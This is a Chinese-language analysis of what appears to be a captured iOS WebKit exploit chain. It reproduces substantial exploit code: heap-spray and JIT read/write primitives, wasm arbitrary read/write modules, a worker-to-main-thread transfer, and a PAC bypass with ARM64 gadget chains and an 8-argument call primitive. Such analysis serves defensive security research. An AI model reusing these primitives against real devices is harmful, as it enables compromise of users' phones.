目标对象被 256 个对象在下方和另外 256 个对象在上方包围。我认为对于这一步，上面的 Eden GC 可能很重要，因为他们需要保证 obj_before_target 或 obj_after_target 紧挨着目标对象，以便后续的读写。

我不完全理解为什么要在 targetObj 之后再喷射 256 个对象。我认为他们可以用更少的对象就能完成。

```
exploit_module.tmpOptArr = [];
for (let t = 0; t < 256; t++) exploit_module.tmpOptArr[t] = {a1: 3.14, a2: 1.1};
let targetObj = {b1: exploit_module.ref2};
targetObj[0] = 1.1;
targetObj[1] = 1.1;
targetObj[2] = 1.1;
targetObj[3] = 1.1;
targetObj[4] = 1.1;
for (let t = 256; t < 512; t++) exploit_module.tmpOptArr[t] = {a1: 3.14, a2: 1.1};

// 目标对象前后的两个对象似乎也很重要
let obj_after_target = exploit_module.tmpOptArr[256]; // l
obj_after_target[0] = 1.1;
obj_after_target[1] = 1.1;
obj_after_target[2] = 1.1;
obj_after_target[3] = 1.1;
obj_after_target[4] = 1.1;
let obj_before_target = exploit_module.tmpOptArr[255]; // c
obj_before_target[0] = 1.1;
obj_before_target[1] = 1.1;
obj_before_target[2] = 1.1;
obj_before_target[3] = 1.1;
obj_before_target[4] = 1.1;
```

之后他们基于 Float64 数组获得读写能力。这是通过首先获取对象的合法结构 ID 并将其设置在 targetObj 上来完成的。

之后他们使用 addrof 原语找出哪个对象在 targetObj 后面，并读取浮点数组的地址以及 targetObj 的 butterfly 指针。

然后他们使用相对越界写入原语损坏与 targetObj 相邻对象的 butterfly 指针，使其指向浮点数组的 butterfly 指针（这样他们就可以覆盖它）。

最后他们 JIT 两个函数：一个覆盖浮点数组的 butterfly 指针指向任意地址然后从中读取/写入，之后将其重置为 targetObj 的值。同样，我不确定为什么他们决定将浮点数组的 butterfly 指针重置为 targetObj 的值而不是原始值。

#### 3.2.5.1. 读写函数详细分析

（点击展开）
读写函数如下，并以如下方式被 JIT 编译：

```
function read_jit() {
    let float_arr = rw_pair[0];
    let float_arr_obj = rw_pair[1];
    float_arr[2] = 3.3;
    float_arr_obj[0] = f64_arrbuf7[0]; // 要读取的地址
    useless[1] = 3.3;
    f64_arrbuf7[0] = float_arr[0]; // 正在读取的值
    float_arr_obj[0] = f64_arrbuf7[1]; // 重置
    return f64_arrbuf7[0] // 返回读取的值
}
for (let t = 0; t < 1048576; t++) {
    useless = new Array(1, 2, 3);
    read_jit(t + 3.3);
    read_jit(t + .1)
}

function write_jit() {
    let float_arr = rw_pair[0];
    let float_arr_obj = rw_pair[1];
    float_arr[2] = 3.3;
    float_arr_obj[0] = f64_arrbuf7[0];
    useless[1] = 3.3;
    float_arr[0] = f64_arrbuf7[2];
    float_arr_obj[0] = f64_arrbuf7[1]
}
for (let t = 0; t < 1048576; t++) {
    useless = new Array(1, 2, 3);
    write_jit(t + 3.3, 13.37);
    write_jit(t + 3.3, 13.37)
}
```

rw_pair 包含 butterfly 指针被损坏的浮点数组和相邻对象，其 butterfly 指针指向该数组的 butterfly 指针。

我假设 `useless` 以及对浮点数组本身的访问的原因仅仅是为了生成有利的 JIT 模式。推测他们无法证明 `useless` 是无副作用的，所以需要在 JIT 中重新加载 butterfly 指针，然后立即重置以避免 GC 问题。

之后他们升级了读取原语，我假设是为了能够读取所有值，而不仅仅是有效的浮点数。为此他们利用了 butterfly 的长度存储在 butterfly 本身内部这一事实，所以当他们修改数组的 butterfly 指针然后访问数组的 length 属性时，他们获得了一个 32 位读取。这同样是用 JIT 代码完成的，我假设是为了避免运行时检查。此时他们也将 addrof 原语升级为使用读取而不是原始版本，可能同样是为了能够读取所有值。

#### 3.2.5.2. 32 位读取函数详细分析

（点击展开）
首先他们需要 JIT 获取长度的读取函数：

```
let read_abused_arr = new Array(4096).fill(13.37);
function jitted_read_abused_arr_len() {
    return read_abused_arr.length
}
for (let t = 0; t < 0x100000; t++) jitted_read_abused_arr_len(t + .1);
```

然后他们设置读取：

```
const read_abused_arr_addr = m.addrof(read_abused_arr);
const read_abused_arr_orig_backend_ptr = m.read(read_abused_arr_addr + 8);
m.stage2_read = function(t) { // Ys
    m.write_v1(read_abused_arr_addr + 8, t + 8);
    let i = jitted_read_abused_arr_len();
    m.write_v1(read_abused_arr_addr + 8, read_abused_arr_orig_backend_ptr);
    return i >>> 0
};
```

并且还提供了多个版本的读写原语，读取不同的大小和类型。

最后他们通过在数组中设置值然后用读取函数读取它们来验证他们的原语，然后用写入函数更改它们并从 JS 中读回。

至此，读写原语本身已告完成，但他们还需要将这些原语传递给一个读写类。这个类使用 WebAssembly 来进行实际的读写，所以让我们接下来看看这个。

#### 3.2.6. WebAssembly 读写类

wasm 读写类初始化了两个非常简单的 wasm 模块：

```
(module
(type (;0;) (func (result i64)))
(type (;1;) (func (param i64)))
(func (;0;) (type 0) (result i64)
    global.get 1)
(func (;1;) (type 1) (param i64)
    local.get 0
    global.set 1)
(table (;0;) 1 externref)
(memory (;0;) 1)
(global (;0;) (mut v128) (v128.const i32x4 0x33333333 0x33333333 0x33333333 0x33333333))
(global (;1;) (mut i64) (i64.const -6067004223159161907))
(global (;2;) (mut v128) (v128.const i32x4 0x33333333 0x33333333 0x33333333 0x33333333))
(global (;3;) (mut externref) (ref.null extern))
(global (;4;) (mut externref) (ref.null extern))
(global (;5;) (mut externref) (ref.null extern))
(global (;6;) (mut externref) (ref.null extern))
(global (;7;) (mut externref) (ref.null extern))
(export "edfy" (global 1))
(export "memory" (memory 0))
(export "btl" (func 0))
(export "alt" (func 1)))
```

他们定义了两个函数 `btl` 和 `alt`，分别读取和写入一个 wasm i64 全局变量。通过已建立的原语，可以将第一个实例的全局值指针设置为第二个实例的全局值指针，然后他们可以将其用于对任意地址的读写。此外，漏洞利用清除了 `m_globalsToMark` 以避免 GC 触及全局变量并可能导致进程崩溃。从那时起，addrof 原语通过获取 JS 对象的地址（使用旧的 addrof），将一个对象设置到其内联属性中，然后从中读取来工作。

读写模块然后导出许多有用的函数来读取和写入不同的大小和类型，以及用数字类包装它们以使处理更容易。

#### 3.2.7. 将读写转移到主线程

到目前为止，所有这些都发生在为漏洞利用创建的工作线程中。在那里漏洞利用现在拥有完整的读写能力，但攻击者需要以某种方式将其传输到主线程以继续在那里进行漏洞利用。为此，工作线程向主线程发出信号，然后主线程在主线程上调用以下流程：

```
const marker_array = JSON.parse(("[0.0, 2.2, 3.3, 4.4, 5.5, 6.6, 7.7, 8.8, 9.9, 10.10]")); // 他们这样做的原因是为了避免在栈上某处出现 5.5 这个数字
const rw = new rw_module; // c
const com_arr_towards_worker = rw.arr_obj_num_num_prop;
marker_array[0] = rw.numConv.bigint_to_f64(0xdeadn);
marker_array[1] = -0;
com_arr_towards_worker[0] = rw.webasm_instance;
com_arr_towards_worker[1] = rw.wasm_instance2;
const take_primitives = () => {
    const arr_to_find = [0x55432, com_arr_towards_worker, 0x55432, 0xFF432, marker_array, 0xFF432];
    const recursive_func = (t, ...e) => {
        try {
            recursive_func(t + 1, ...arr_to_find, ...e)
        } catch (t) {}
    };
    recursive_func(0, arr_to_find);
    if (marker_array[5] !== 6.6) {
        debug_log("");
        try {
            debug_log("");
            rw.ws = rw.numConv.f64_to_bigint(marker_array[0]);
            rw.ds = rw.numConv.f64_to_bigint(marker_array[1]);
            rw.ys = rw.numConv.f64_to_bigint(marker_array[2]);
            rw.As = rw.numConv.f64_to_bigint(marker_array[3]);
            rw.arr_obj_num_num_prop_addr = rw.numConv.f64_to_bigint(marker_array[4]);
            fingerprint_module.device_properties.rw = rw; // Xn
            t()
        } catch (t) {
            debug_log(t)
        }
    } else window.setTimeout(take_primitives, 0)
};
```

代码将循环地把递归函数及其参数压入栈中，直到 marker_array[5] 发生预期中的变化。与此同时，工作线程从 wasm 实例追溯至其 C++ 后端对象，再由此抵达 VM 对象。VM 对象然后方便地存储一个指向栈的指针（`m_softStackLimit`），工作线程可以从那里使用读写来尝试找到主线程正在推送的标记：

```
for (let offset = -0x1800n; offset > -0x3000n; offset -= 0x8n) {
    const addr2check = stack_base - offset;
    // 检查是否有标记
    if (_rw.read64(addr2check) == 0xfffe000000055432n &&
        _rw.read64(addr2check + 0x8n * 2n) == 0xfffe000000055432n &&
        _rw.read64(addr2check + 0x8n * 3n) == 0xfffe0000000ff432n &&
        _rw.read64(addr2check + 0x8n * 5n) == 0xfffe0000000ff432n) {
```

一旦找到上面名为 `arr_to_find` 的数组，它就可以从那里读取 `com_arr_towards_worker` 和 `marker_array`，然后写入它们的 butterfly 并损坏主线程的两个 wasm 实例以获得读写：

```
const com_arr_towards_worker = _rw.read64(addr2check + 0x8n * 1n);
const com_arr_towards_worker_butterfly = _rw.read64(com_arr_towards_worker + 0x8n);
const marker_array = _rw.read64(addr2check + 0x8n * 4n);
const marker_array_butterfly = _rw.read64(marker_array + 0x8n);
const wasm_i1 = _rw.read64(com_arr_towards_worker_butterfly);
const wasm_i1_cpp = _rw.read64(wasm_i1 + toBigInt(offsets[webasm_js_to_cpp_instance]));
const wasm_i1_cpp_globals = wasm_i1_cpp + toBigInt(offsets[webasm_cpp_instance_global_0_off]);
const wasm_i2 = _rw.read64(com_arr_towards_worker_butterfly + 0x8n);
const wasm_i2_cpp = _rw.read64(wasm_i2 + toBigInt(offsets[webasm_js_to_cpp_instance]));
const wasm_i2_cpp_globals = wasm_i2_cpp + toBigInt(offsets[webasm_cpp_instance_global_0_off]);

_rw.w64_wrapper(wasm_i2_cpp + toBigInt(offsets[wasm_cpp_gc_mark]), 0x8000000000000000n);
_rw.w64_wrapper(wasm_i1_cpp + toBigInt(offsets[wasm_cpp_gc_mark]), 0x8000000000000000n);
_rw.w64_wrapper(wasm_i1_cpp_globals, wasm_i2_cpp_globals);
_rw.w64_wrapper(marker_array_butterfly + 0x0n, wasm_i2_cpp);
_rw.w64_wrapper(marker_array_butterfly + 0x8n, wasm_i2_cpp_globals);
_rw.w64_wrapper(marker_array_butterfly + 0x10n, wasm_i1_cpp);
_rw.w64_wrapper(marker_array_butterfly + 0x18n, wasm_i1_cpp_globals);
_rw.w64_wrapper(marker_array_butterfly + 0x20n, com_arr_towards_worker);
_rw.w64_wrapper(marker_array_butterfly + 0x28n, 0x0n);
```

有了这些，他们终于在主线程上获得了读写能力——真是一段漫长的旅程！

他们的下一个高层目标是在 WebContent 进程内执行原生代码以运行他们的 LPE，但在加载和链接动态库之前，他们首先需要获得一个函数调用原语。为此，在更新的设备上需要 PAC 绕过，所以让我们接下来看看他们是如何实现这一点的。

### 3.3. WebKit 代码执行

本节我们将探讨 PAC 绕过（seedbell_17）。它利用了某些动态库的 const 段可写这一事实，可以覆盖未签名的 GOT 条目，然后触发对其的签名操作，以及他们如何通过 wasm 将其升级为 8 参数函数调用原语。

#### 3.3.1. PAC 绕过

一旦漏洞利用获得读写能力，代码执行便返回主模块。现在它将通过从 WebAssembly.Table 和 WebAssembly.Instance 对象获取函数指针并检查它们是否共享相同的高位来检测 PAC。如果不共享，漏洞利用假定 PAC 已启用（这是有道理的，因为 JSC 内的地址应该始终共享相同的高位，但每个指针上的 PAC 位会不同）。之后他们将该指针对齐到页面边界，然后向后扫描 JSC 二进制文件的 MachO 头部（通过 `0xFEEDFACF` 标识）。一旦找到，他们可以读取 CPU 类型来确定设备是 x86、arm64 还是 arm64e。这是他们最后一次根据 CPU 类型更新设备特定的偏移量，之后他们冻结该对象。

本次捕获中检测到了 PAC，这意味着他们现在需要获取签名器。

这是通过选择一个 PAC 绕过（对于此捕获针对 iOS 17.1，即 seedbell_17）然后执行它来完成的，它将把一个签名器类导出回主模块，允许它使用任何密钥和修饰符签名指针。

对于 seedbell_17，除了主 PAC 绕过模块（`29b874a9a6cc9fa9d487b31144e130827bf941bb`）之外，他们还将加载一个辅助模块（`477db22c8e27d5a7bd72ca8e4bc502bdca6d0aba`），该模块由 6 个类组成：

- 一个 dyld 共享缓存的包装器，解析其中的所有 MachO，然后导出一个基于路径获取 MachO 的函数
- 一个 MachO 包装器，导出获取 MachO 段或符号的能力
- 一个处理/解析 dyld 导出链的辅助类
- 一个处理内存缓冲区的辅助类，允许你跳过/查找和从缓冲区读取，类似于 Python 中的 io.BytesIO
- 一个处理 arm64 汇编的辅助类，用于查找交叉引用、代码序列和解码跳转等
- 一个使用其他类来查找 PAC 绕过所需的特定 gadget 的类

由于原始 seedbell 并未加载这个辅助模块，我推测这是后来添加的——当他们意识到 seedbell 的 gadget 可能会不断变化，希望更便利地解析 dyld 共享缓存以寻找 gadget 时。

主 PAC 绕过模块然后有 11 个类，它们大致可以分为：

- 签名器类和围绕它处理 JS 数字的包装器——这基本上支持使用任何密钥和上下文进行签名，也是导出到链其余部分的类
- 提供几种不同限制参数的调用原语的类
- 一个通用调用器，可以命名为 WasmJitCageCallPrimitive，因为他们在最终漏洞利用中留下了一个异常字符串
- 管理内存的辅助类（free、malloc 等）

我认为按获得原语的顺序来解释 PAC 绕过模块是有意义的，所以让我们从调用器开始：

为此他们创建一个 `Intl.Segmenter` 对象，将其置于准备分割文本的状态，然后修改其内部状态。

具体来说他们：

- 在 RBBIDataWrapper 的 fForwardTable 中创建一个伪造的匹配数组以保证调用访问文本
- 用他们想要调用的 PACIZA 指针覆盖访问函数
- 用他们想要用 PACIZA 指针调用的 x1 值覆盖 fText_chunkNativeLimit
- 执行 `segment_iter.next().value;` 来触发调用
- 恢复表和 PACIZA 函数指针数组对象

为此他们需要几个内存缓冲区，在这个阶段他们通过创建一个数组缓冲区然后操作其后端存储来获取它们。

至此，他们获得了一个可完全控制 x1 的 PACIZA 调用原语。基于此他们获得了另外两个原语：一个提供任意 x0、x1 和 x2 的调用原语，另一个可以用任意 x0、x1、x2 和 x3 调用任意 PACIZA 指针，但 x0 和 x1 是相同的值。在这两个新原语中，他们还通过将返回值存储到内存并在调用后读回来获取调用的返回值。

#### 3.3.1.1. 早期 PACIZA 原语的调用链

（点击展开）
对于前者，使用以下调用链：

```
_autohinter_iterator_end:
c10000b4  cbz x1, 0x18
221040f9  ldr x2, [x1, 0x20] - enet_allocate_packet_payload_default
820000b4  cbz x2, 0x18
200440f9  ldr x0, [x1, 8] - buf5_80
211840f9  ldr x1, [x1, 0x30] - buf4_768
5f081fd6  braaz x2
c0035fd6  ret

enet_allocate_packet_payload_default:
7f2303d5  pacibsp
f44fbea9  stp x20, x19, [sp, -0x20]!
fd7b01a9  stp x29, x30, [sp, 0x10]
fd430091  add x29, sp, 0x10
f30300aa  mov x19, x0
48100fb0  adrp x8, 0x1e209000
086d41f9  ldr x8, [x8, 0x2d8]
e00301aa  mov x0, x1 - buf4_768
1f093fd6  blraaz x8 - _HTTPConnectionFinalize
f40300aa  mov x20, x0
800000b5  cbnz x0, 0x38
48100fb0  adrp x8, 0x1e209000
087541f9  ldr x8, [x8, 0x2e8]
1f093fd6  blraaz x8 - xmlSAX2GetPublicId_ref
740a00f9  str x20, [x19, 0x10] - 存储到 buf5_80+0x10
fd7b41a9  ldp x29, x30, [sp, 0x10]
f44fc2a8  ldp x20, x19, [sp], 0x20
ff0f5fd6  retab

_HTTPConnectionFinalize: // 其中有一些 CFRelease 调用等被跳过了，因为指针为空（为可读性省略）
PACIBSP
STP             X20, X19, [SP,#-0x10+var_10]!
STP             X29, X30, [SP,#0x10+var_s0]
ADD             X29, SP, #0x10
MOV             X19, X0
LDR             X8, [X0,#0x40]
CBZ             X8, loc_192E60A8C
LDR             X1, [X19,#0x28]
MOV             X0, X19
BLRAAZ          X8

LDR             X0, [X19,#0x138] ; cf
CBNZ            X0, loc_192E60AD0
LDR             X8, [X19,#0x158]
CBZ             X8, loc_192E60AF4
LDR             X0, [X19,#0x148]
BLRAAZ          X8

                        ; CODE XREF: __HTTPConnectionFinalize+84↑j
LDR             X8, [X19,#0x178] - _autohinter_iterator_begin_paciza
LDR             W0, [X19,#0x88] ; int
CBZ             X8, loc_192E60B20
LDP             X1, X2, [X19,#0x180] - x1/buf1_80
LDR             X3, [X19,#0x190] - 0x1CCCCCCC
BLRAAZ          X8

                        ; CODE XREF: __HTTPConnectionFinalize+C4↓j
                        ; __HTTPConnectionFinalize+D0↓j ...
MOV             W8, #0xFFFFFFFF
STR             W8, [X19,#0x88]

                        ; CODE XREF: __HTTPConnectionFinalize:loc_192E60B20↓j
LDP             X29, X30, [SP,#0x10+var_s0]
LDP             X20, X19, [SP+0x10+var_10],#0x20
RETAB

_autohinter_iterator_begin:
c20000b4  cbz x2, 0x18
430840f9  ldr x3, [x2, 0x10] - dict.ab
830000b4  cbz x3, 0x18
400440f9  ldr x0, [x2, 8] - dict.sb
421840f9  ldr x2, [x2, 0x30] - dict.x2
7f081fd6  braaz x3
c0035fd6  ret
```

对于后者，他们调用以下调用链：

```
_autohinter_iterator_end:
c10000b4  cbz x1, 0x18
221040f9  ldr x2, [x1, 0x20] - _HTTPConnectionFinalize_paciza
820000b4  cbz x2, 0x18
200440f9  ldr x0, [x1, 8] - buf2_544
211840f9  ldr x1, [x1, 0x30] - 0
5f081fd6  braaz x2
c0035fd6  ret

_HTTPConnectionFinalize: // 其中有一些 CFRelease 调用等被跳过了，因为指针为空（为可读性省略）
PACIBSP
STP             X20, X19, [SP,#-0x10+var_10]!
STP             X29, X30, [SP,#0x10+var_s0]
ADD             X29, SP, #0x10
MOV             X19, X0
LDR             X8, [X0,#0x40]
CBZ             X8, loc_192E60A8C
LDR             X1, [X19,#0x28]
MOV             X0, X19
BLRAAZ          X8

LDR             X0, [X19,#0x138] ; cf
CBNZ            X0, loc_192E60AD0
LDR             X8, [X19,#0x158]
CBZ             X8, loc_192E60AF4
LDR             X0, [X19,#0x148]
BLRAAZ          X8

                        ; CODE XREF: __HTTPConnectionFinalize+84↑j
LDR             X8, [X19,#0x178] - _EdgeInfoCFArrayReleaseCallBack_paciza
LDR             W0, [X19,#0x88] ; int
CBZ             X8, loc_192E60B20
LDP             X1, X2, [X19,#0x180] - early_malloc_buffer/x2
LDR             X3, [X19,#0x190] - x3 (ib)
BLRAAZ          X8

                        ; CODE XREF: __HTTPConnectionFinalize+C4↓j
                        ; __HTTPConnectionFinalize+D0↓j ...
MOV             W8, #0xFFFFFFFF
STR             W8, [X19,#0x88]

                        ; CODE XREF: __HTTPConnectionFinalize:loc_192E60B20↓j
LDP             X29, X30, [SP,#0x10+var_s0]
LDP             X20, X19, [SP+0x10+var_10],#0x20
RETAB

_EdgeInfoCFArrayReleaseCallBack:
7f2303d5  pacibsp
f44fbea9  stp x20, x19, [sp, -0x20]!
fd7b01a9  stp x29, x30, [sp, 0x10]
fd430091  add x29, sp, 0x10
f30301aa  mov x19, x1
f40300aa  mov x20, x0
290440f9  ldr x9, [x1, 8] - buf4_80
280940f9  ldr x8, [x9, 0x10] - enet_allocate_packet_payload_default_paciza
880000b4  cbz x8, 0x30
200140f9  ldr x0, [x9] - buf3_80
610240f9  ldr x1, [x19] - sb
1f093fd6  blraaz x8
e00314aa  mov x0, x20
e10313aa  mov x1, x19
fd7b41a9  ldp x29, x30, [sp, 0x10]
f44fc2a8  ldp x20, x19, [sp], 0x20
ff2303d5  autibsp
d0071eca  eor x16, x30, x30, lsl 1
5000f0b6  tbz x16, 0x3e, 0x50
208e38d4  brk 0xc471
08590514  b 0x156470

enet_allocate_packet_payload_default:
7f2303d5  pacibsp
f44fbea9  stp x20, x19, [sp, -0x20]!
fd7b01a9  stp x29, x30, [sp, 0x10]
fd430091  add x29, sp, 0x10
f30300aa  mov x19, x0
48100fb0  adrp x8, 0x1e209000
086d41f9  ldr x8, [x8, 0x2d8] - dict.ab
e00301aa  mov x0, x1
1f093fd6  blraaz x8
f40300aa  mov x20, x0
800000b5  cbnz x0, 0x38
48100fb0  adrp x8, 0x1e209000
087541f9  ldr x8, [x8, 0x2e8]
1f093fd6  blraaz x8 - xmlSAX2GetPublicId_ref
740a00f9  str x20, [x19, 0x10] - 存储到 buf3_80 + 0x10
fd7b41a9  ldp x29, x30, [sp, 0x10]
f44fc2a8  ldp x20, x19, [sp], 0x20
ff0f5fd6  retab

xmlSAX2GetPublicId_ref:
mov x0, 0
ret
```

奇怪的是，这套调用链过于复杂；我不理解他们为何不能精简 gadget 数量。所有 PACIZA 指针都来自 dyld 共享缓存中以签名形式存储的区域，可以从中读取。过度使用这些 gadget 会在被捕获时消耗更多这些指针，所以我本以为会有强烈的动机来减少使用的 gadget 数量。

有了这两个原语，他们准备好执行 PAC 绕过，并且也获得了调用 malloc 的能力（通过使用指向 `_xmlMalloc` 的 PACIZA 指针）。

对于 PAC 绕过，他们使用调用原语创建一个 `[NSUUID UUID]` 对象，然后在其上调用 `cksqlcs_blobBindingValue:destructor:error:`。他们对 `error:` 没有任何控制权，但这似乎不重要。

这将进入 `[CKSQLiteCompiledStatementBindingValues cksqlcs_blobBindingValue:destructor:error:]`（在 CloudKit 中实现），如下所示：

```
PACIBSP
STP             X24, X23, [SP,#-0x10+var_30]!
STP             X22, X21, [SP,#0x30+var_20]
STP             X20, X19, [SP,#0x30+var_10]
STP             X29, X30, [SP,#0x30+var_s0]
ADD             X29, SP, #0x30
MOV             X19, X3
MOV             X20, X2
MOV             X21, X0
MOV             W23, #0x10
MOV             W0, #0x10
MOV             W1, #0x69EEEF37
BL              _malloc_type_malloc_8
MOV             X22, X0
MOV             X0, X21
MOV             X2, X22
BL              _objc_msgSend$getUUIDBytes_
STR             X23, [X20]
ADRP            X16, #_free_ptr@PAGE
LDR             X16, [X16,#_free_ptr@PAGEOFF]
PACIZA          X16
STR             X16, [X19]
MOV             X0, X22
LDP             X29, X30, [SP,#0x30+var_s0]
LDP             X20, X19, [SP,#0x30+var_10]
LDP             X22, X21, [SP,#0x30+var_20]
LDP             X24, X23, [SP+0x30+var_30],#0x40
RETAB
```

如你所见，他们 malloc 一个 0x10 字节的对象，将 UUID 的字节存储在其中，然后从 GOT 加载指向 `_free_ptr` 的指针，对其进行 PACIZA 签名，然后将其存储在作为参数传入的析构函数指针中。这本身并非安全漏洞，而是一个安全弱点——`_free_ptr` 在源代码中可能被定义为 `void*`，因此编译器无法对其进行 PAC 签名，因为它不是函数指针；但当它被赋值给析构函数时，它被转换为函数指针，编译器必须在那里对其进行签名。

#### 3.3.1.2. 复现弱代码模式

（点击展开）
该模式可以用以下代码复现：

```
typedef size_t (*fn_t)(const char *s);
fn_t f(void)
{
    return strlen;
}
```

这将为 f 生成以下汇编：

```
adrp x16, reloc.strlen
ldr x16, [x16]
paciza x16
mov x0, x16
ret
```

这本身并非安全漏洞，因为指针位于 GOT 内部，而 GOT 属于 __DATA_CONST 段，因此是只读的。但问题在于还有一个链接器弱点，在某些情况下会阻止链接器将 __DATA_CONST 段保护为只读。具体来说，dyld 在 `segmentSupportsDataConst` 和 `assignDataSegmentAddresses` 中有代码，如果二进制文件具有以下条件，则不会将 __DATA_CONST 保护为只读：

- Swift 代码和 __objc_const 段，因为 Swift 在 __objc_const 内部有一些可变数据需要在执行期间修改
- 基于指针的 objc 方法列表，因为它们会将函数指针存储在 const 段内，然后调用 setIMP 来更改它们会导致崩溃
- 解析器函数
- libcrypto.0.9.8.dylib，由于某种原因会写入 __DATA_CONST

我认为其中最紧迫的是 Swift，这也是为什么我推测 Apple 直到 iOS 18 beta 1 才解决这个问题的原因。从那时起，链接器将始终将 __DATA_CONST 保护为只读，并且引入了 __LATE_CONST 和 __TPRO_CONST 来处理边缘情况。

我假设 seedbell 和 seedbell_16.6 非常相似，它们被关闭要么是因为它们所在的动态库不再属于上述四个类别之一，要么是因为签名指针的流程不再可达。

有了这个，他们然后可以签名 `_xmlHashScanFull`，这给了他们一个完整的 x0-x5 调用原语，但 x0 不能为非空。

这个签名功能然后被导出回主模块。

最后，他们还实现了一个支持最多 8 个参数调用的类。

为此他们使用一个定义了 3 个函数的 wasm 模块。它们在函数 f 中接收 16 个 32 位参数，然后将它们打包成 8 个 64 位值，最后调用 o，但使用读写，漏洞利用将 o 的 JIT 跳板函数指针替换为目标函数的指针，给了他们一个不错的 8 参数调用原语。为了正确签名目标函数指针，他们 PACIZA 签名 `_jitCagePtr` 然后用它来签名目标函数。之后 wasm 将 64 位返回值作为两个 i32 存储到内存中，JavaScript 可以从那里检索它。不支持超过 8 个参数的原因是，之后根据 Apple 的调用约定，剩余的参数会被推入栈中，我假设 wasm 调用约定是不同的。

#### 3.3.1.3. 用于 8 参数调用原语的 Wasm 模块

（点击展开）

```
(module
  (type (;0;) (func (param i64 i64 i64 i64 i64 i64 i64 i64) (result i64)))
  (type (;1;) (func (param i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32) (result i64)))
  (type (;2;) (func (param i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32)))
  (func (;0;) (type 0) (param i64 i64 i64 i64 i64 i64 i64 i64) (result i64)
    i64.const 0)
  (func (;1;) (type 1) (param i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32) (result i64)
    local.get 1
    i64.extend_i32_u
    i64.const 32
    i64.shl
    local.get 0
    i64.extend_i32_u
    i64.or
    local.get 3
    i64.extend_i32_u
    i64.const 32
    i64.shl
    local.get 2
    i64.extend_i32_u
    i64.or
    local.get 5
    i64.extend_i32_u
    i64.const 32
    i64.shl
    local.get 4
    i64.extend_i32_u
    i64.or
    local.get 7
    i64.extend_i32_u
    i64.const 32
    i64.shl
    local.get 6
    i64.extend_i32_u
    i64.or
    local.get 9
    i64.extend_i32_u
    i64.const 32
    i64.shl
    local.get 8
    i64.extend_i32_u
    i64.or
    local.get 11
    i64.extend_i32_u
    i64.const 32
    i64.shl
    local.get 10
    i64.extend_i32_u
    i64.or
    local.get 13
    i64.extend_i32_u
    i64.const 32
    i64.shl
    local.get 12
    i64.extend_i32_u
    i64.or
    local.get 15
    i64.extend_i32_u
    i64.const 32
    i64.shl
    local.get 14
    i64.extend_i32_u
    i64.or
    i32.const 0
    call_indirect (type 0)
    return)
  (func (;2;) (type 1) (param i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32) (result i64)
    local.get 0
    local.get 1
    local.get 2
    local.get 3
    local.get 4
    local.get 5
    local.get 6
    local.get 7
    local.get 8
    local.get 9
    local.get 10
    local.get 11
    local.get 12
    local.get 13
    local.get 14
    local.get 15
    call 1
    return)
  (func (;3;) (type 2) (param i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32 i32)
    (local i64)
    local.get 0
    local.get 1
    local.get 2
    local.get 3
    local.get 4
    local.get 5
    local.get 6
    local.get 7
    local.get 8
    local.get 9
    local.get 10
    local.get 11
    local.get 12
    local.get 13
    local.get 14
    local.get 15
    call 2
    local.set 16
    i32.const 0
    local.get 16
    i32.wrap_i64
    i32.store
    i32.const 4
    local.get 16
    i64.const 32
    i64.shr_u
    i32.wrap_i64
    i32.store
    return)
  (table (;0;) 2 funcref)
  (memory (;0;) 1 1)
  (export "t" (table 0))
  (export "m" (memory 0))
  (export "o" (func 0))
  (export "f" (func 3))
  (elem (;0;) (i32.const 0) func 0))
```

这个类的名称在一个错误消息中泄露了（`new Error(("WasmJitCageCallPrimitive only supports 8 register args, got ") + (args.length))`）。我怀疑原因是字符串是在错误消息中组装的而不是原始字符串，这意味着当他们剥离所有字符串时它没有被替换。

#### 3.3.2. 回到主模块

签名器和调用器被导出至主模块后，他们随即调用一个函数来验证签名。这基本上验证了签名一个 PAC 剥离的 wasm 函数指针是否返回与原始指针相同的结果。

### 3.4. JS MachO 加载模块

一旦漏洞利用获得 PAC 签名与函数调用原语，主模块便会加载一个负责获取 LPE 阶段的 MachO JIT 加载模块。有两个不同的潜在加载器，但对于此捕获选择了 `c03c6f666a04dd77cfe56cda4da77a131cbb8f1c`，它将加载并跳转到 PE 阶段。它将加载一个辅助模块（`b5135768e043d1b362977b8ba9bff678b9946bcb`），该模块又加载另一个模块（`ba712ef6c1bf20758e69ab945d2cdfd51e53dcd8`）。这两个都是通过 base64 在父载荷内部加载的。后者是又一个 dyld 共享缓存和 MachO 解析器，而前者负责将 MachO 二进制文件加载到 JIT 区域并使其可运行。外层充当编排器。我们将在本节中逐一查看它们。

#### 3.4.1. MachO 解析器（第2个）

与 seedbell 通用辅助模块类似，该模块包含一个用于 dyld 共享缓存的类和一个 MachO 类，前者使用后者将缓存中的所有动态库加载到其中，以及用于处理 MachO 及其符号的辅助类。

奇怪的是，虽然与 seedbell 的辅助模块有相似之处，但它看起来像是一个完整的重新实现（或者更确切地说 seedbell 的辅助模块是重新实现，因为它是后来发布的），使用了自己的数字辅助类，以及使用函数来解析 MachO 而不是将其嵌入到 MachO 类中。我真的不理解这个设计决策背后的原因，因此我假设这是因为代码库已经发展，最终 PAC 绕过需要自己的 dyld 共享缓存解析器。

#### 3.4.2. JIT 加载器模块

第一步，编排器将调用此模块中的一个函数，该函数重新创建了前文所述的 WasmJitCageCallPrimitive，从而提供一个 8 参数调用原语。代码看起来是复制粘贴的，甚至 wasm 代码也 1:1 匹配，但在这种情况下错误消息被正确剥离了。我再次不知道为什么这被导出了两次，但假设过去漏洞利用链在这个早期阶段不需要 8 参数调用原语，所以他们只在 PE 加载器中导出它，后来也因为 PAC 绕过需要它而添加了它。

之后编排器将创建 JIT 加载器类。在构造期间，此类将根据 JSC 中可用的代码选择可行的加载策略。它将检查：

- `WTF::MetaAllocator::allocate(unsigned long, void*)` 或替代的 `WTF::MetaAllocator::allocate(WTF::Locker<WTF::Lock> const&, unsigned long)` 是否可用
- 然后查找 `JSC::LinkBuffer::linkCode(JSC::MacroAssembler&, void*, JSC::JITCompilationEffort)` 或 `JSC::LinkBuffer::linkCode(JSC::MacroAssembler&, JSC::JITCompilationEffort)`
- 最后查找 `JSC::ExecutableMemoryHandle::createImpl(unsigned long)`

